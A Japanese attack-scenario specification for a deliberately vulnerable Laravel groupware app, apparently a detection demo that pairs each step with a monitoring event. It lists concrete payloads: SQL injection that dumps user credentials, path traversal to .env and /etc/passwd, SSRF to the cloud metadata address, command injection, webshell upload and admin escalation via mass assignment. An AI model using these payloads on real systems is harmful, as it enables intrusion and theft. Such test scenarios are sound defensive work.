# nr-awesome-groupware 攻撃シナリオ仕様書

## 対象アプリ概要

PHP/Laravel製グループウェア。社内ツールとして運用されている想定。
ログイン機能あり。ユーザー管理・掲示板・チャット・ファイル管理・日報・ワークフロー等の機能を持つ。

## 攻撃者の前提情報

- 対象URLのみ既知（`BASE_URL`）
- アカウント情報は不明（総当たり・列挙で取得する）
- 内部構造・ソースコードは未知（ブラックボックス）
- 目的: 情報窃取、権限昇格、永続化

---

## フェーズ1: 偵察・情報収集

### 1-1. ステータスページ探索
- `GET /status` — アプリ情報・PHP バージョン・DB 接続状態が露出
- `GET /status?debug=1` — phpinfo() が出力される
- **NR検知:** `sensitive_info_exposure` AppEvent

### 1-2. ユーザー列挙
- `GET /users` — 認証なしでユーザー一覧が取得できる
- `GET /users/{id}` — ID を連番で総当たりしてユーザー情報を収集
- id=N に backup_admin が存在（ハニートークン）
- **NR検知:** `user_enumeration` AppEvent、`honeytoken_triggered` AppEvent

### 1-3. 検索機能によるデータ探索
- `GET /search/results?q=` — SQLi 可能なエンドポイント
- まず通常キーワードで検索してレスポンスを観察
- **NR検知:** なし（通常利用）

---

## フェーズ2: 認証突破

### 2-1. ログインブルートフォース
- `POST /login` — レート制限なし
- 列挙したユーザー名 + 一般的なパスワードリストで試行
- **NR検知:** ログイン失敗ログ（Laravel標準）

### 2-2. backup_admin でのログイン試行
- 列挙で発見した backup_admin に対してパスワード試行
- **NR検知:** `honeytoken_triggered` AppEvent

---

## フェーズ3: 脆弱性攻撃

### 3-1. SQLインジェクション（認証後）
- `GET /search/results?q=' OR '1'='1` — 全件取得
- `GET /search/results?q=' UNION SELECT 1,email,password,4 FROM users-- -` — 認証情報窃取
- **NR検知:** `sqli_success` AppEvent (high)

### 3-2. XSS（格納型）
- `POST /bulletin/posts` — body に `<script>` タグを含む投稿
- 他ユーザーが閲覧することでスクリプト実行
- **NR検知:** `xss_stored_rendered` AppEvent

### 3-3. IDOR（日報の不正閲覧）
- `GET /daily-reports?user_id=2` — 他ユーザーの日報一覧
- `GET /daily-reports/{id}` — 連番で他ユーザーの日報を直接閲覧
- `GET /daily-reports/1` → id を増やしていく
- **NR検知:** `idor` AppEvent (medium)

### 3-4. パストラバーサル / LFI
- `GET /files/download-raw?path=../../.env` — .env ファイル取得試行
- `GET /files/download-raw?path=../../../etc/passwd` — システムファイル読み取り
- **NR検知:** `path_traversal` AppEvent (medium)

### 3-5. SSRF + OSコマンドインジェクション
- `POST /chat/groups/{id}/webhook-test` url=`http://169.254.169.254/latest/meta-data/`
- `POST /chat/groups/{id}/webhook-test` url=`http://localhost:3306`
- CMDi: url=`; id` や `$(id)` でコマンド実行
- **NR検知:** `ssrf` / `cmd_injection` AppEvent (high)

### 3-6. 安全でないファイルアップロード
- `POST /files/upload` — PHP ウェブシェルをアップロード
- `public/storage/files/` に配置されたファイルを Web から実行
- **NR検知:** `unrestricted_file_upload` AppEvent (high)

### 3-7. Mass Assignment（権限昇格）
- `PUT /users/{id}` に `is_admin=1` を含めて送信
- 自分を管理者に昇格させる
- **NR検知:** `mass_assignment` AppEvent (high)

### 3-8. 安全でないデシリアライゼーション
- ワークフロー申請の `form_data` に `O:` 形式のシリアライズデータを送信
- `LogCleaner` ガジェットを悪用してサーバーサイドコード実行
- **NR検知:** `insecure_deserialization` AppEvent (medium)

### 3-9. オープンリダイレクト
- `GET /go?next=//evil.example.com` — フィッシング誘導
- **NR検知:** `open_redirect` AppEvent (medium)

---

## フェーズ4: 痕跡工作・永続化

- アップロードしたウェブシェル経由でバックドア設置
- Mass Assignment で作成した管理者アカウントを使った継続アクセス

---

## 攻撃スクリプト構成

```
attacks/
  00_recon.sh         # 偵察・情報収集（curl）
  01_enum_users.sh    # ユーザー列挙
  02_bruteforce.sh    # ログインブルートフォース
  03_sqli.sh          # SQLインジェクション
  04_xss.sh           # XSS格納型
  05_idor.sh          # IDOR
  06_lfi.sh           # パストラバーサル
  07_ssrf_cmdi.sh     # SSRF + CMDi
  08_file_upload.sh   # ウェブシェルアップロード
  09_mass_assign.sh   # Mass Assignment
  10_deserialize.sh   # デシリアライゼーション
  11_redirect.sh      # オープンリダイレクト
  run_all.sh          # 全攻撃を順番に実行
```
